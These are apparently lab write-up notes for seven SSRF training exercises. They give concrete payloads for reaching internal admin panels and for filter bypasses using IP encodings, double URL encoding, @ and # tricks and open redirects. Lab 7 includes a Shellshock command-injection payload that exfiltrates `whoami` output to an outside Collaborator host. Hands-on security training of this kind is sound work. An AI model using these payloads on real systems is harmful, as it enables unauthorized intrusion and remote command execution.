# Lab 1: Basic SSRF against the local server

Browsing to `/admin` is blocked directly.

- the app checks stock by sending a backend request via `stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1`
- replacing this URL with `http://localhost/admin` tricks the server into thinking the request comes from the local machine — this grants access to the admin panel, allowing us to delete user Carlos

# Lab 2: Basic SSRF against another back-end system

The admin panel is hosted at `http://192.168.0.X:8080/admin`.

- use Burp Intruder to brute-force the final octet (Number payload, 1 to 255, step 1)
- once the active IP is found, access the admin panel and delete the user Carlos

# Lab 3: SSRF with blacklist-based input filter

Changing `stockApi=...` to `stockApi=http://127.0.0.1/` is blocked.

- the app uses a blacklist-based filter — change `127.0.0.1` to an alternative representation such as `2130706433`, `017700000001`, `127.1`, etc.
- sending `stockApi=http://127.1/` -> 200 OK
- adding `/admin` and sending `stockApi=http://127.1/admin` gets blocked; to bypass it, obfuscate the `a` in `admin` with double-URL encoding (`%2561` for `a`)
- sending `stockApi=http://127.1/%2561dmin` -> 200 OK — we can access the admin panel and delete user Carlos

# Lab 4: SSRF with whitelist-based input filters

Standard URL format: `scheme://[username:password@]host[:port]/path?query#fragment`

**Credential embedding (`@`)** — everything before `@` is credentials:
`http://stock.weliketoshop.net@evil-host/` -> the app's whitelist check matches `stock.weliketoshop.net`, bypassing the restriction, but the real host accessed is `evil-host` (which can itself be `http://localhost/admin`, `http://127.0.0.1/admin`, etc.)

**URL fragment (`#`)**:
`http://evil-host#stock.weliketoshop.net` -> the whitelist check matches `stock.weliketoshop.net`, but everything after `#` is a fragment and is never sent to the server — the request only goes to `evil-host`

**DNS naming hierarchy**:
`http://stock.weliketoshop.net.evil-host/` -> DNS resolves the domain from right to left, so `evil-host` is the main domain and `stock.weliketoshop.net` is just a subdomain — the request points directly to the attacker's server

Exploit steps:

- changing `stockApi=...` to `stockApi=http://127.0.0.1/` gets blocked with the response `External stock check host must be stock.weliketoshop.net`
- sending `stockApi=http://username:password@stock.weliketoshop.net/` responds with `Could not connect to external stock check service`, meaning the app supports embedding credentials
- sending `stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/` (double-encoding the `#` character) -> 200 OK. After decoding, the app removes everything after `#` and stops at `/`, since that's the pathname
- sending `stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos` deletes the Carlos user

# Lab 5: SSRF with filter bypass via open redirection vulnerability

Tampering directly with `stockApi` doesn't work — we can't trick the app into requesting a different host directly (e.g. `stockApi=http://192.168.0.12:8080/admin`).

However, the app has a "Next Product" feature where the `path` parameter is placed directly into the `Location` header, resulting in an open redirect: `GET /product/nextProduct?currentProductId=2&path=/product?productId=3`.

- change the URL to `/product/nextProduct?path=http://192.168.0.12:8080/admin` and feed that whole URL into `stockApi` — the server follows the redirect and returns the admin interface
- if the target URL itself contains an `&`, the app would slice the query string there (treating whatever follows as a separate parameter) — URL-encode the target URL before inserting it into the `path` parameter to avoid this
- delete the Carlos user

# Lab 6: Blind SSRF with out-of-band detection

The app uses analytics software which fetches a URL via the `Referer` header.

- highlight the domain after `http://`, right-click, and select "Insert Collaborator Payload" to replace the real domain with our Burp Collaborator domain: `Referer: http://aq4x4lghqdb7vy7k7sbgmtva51bszin7.oastify.com`
- send the request and click "Poll now"

**Note:** sometimes you'll observe a DNS lookup for the supplied domain but no subsequent HTTP request. This happens because the app tried to make an HTTP request to the domain (triggering the initial DNS lookup), but the actual HTTP connection was blocked by network-level filtering — infrastructure often allows outbound DNS traffic for various purposes while blocking unexpected HTTP connections.

# Lab 7: Blind SSRF with Shellshock exploitation

Install the **Collaborator Everywhere** extension, add the target URL to the target scope, and browse the site. This triggers an HTTP interaction with Burp Collaborator via the `Referer` header, and the HTTP request contains your `User-Agent` string.

- send the request to Burp Intruder (or find it in HTTP history)
- replace the `User-Agent` string with the Shellshock payload: `() { :; }; /usr/bin/nslookup $(whoami).BURP-COLLABORATOR-SUBDOMAIN`
- change the `Referer` header to `http://192.168.0.1:8080`, highlight the final octet (`1`), set the payload type to **Numbers** (1 to 255, step 1), configure resource pooling if needed, and start the attack
- go to the Collaborator tab and click **Poll now** to view the DNS interaction containing the OS user's name
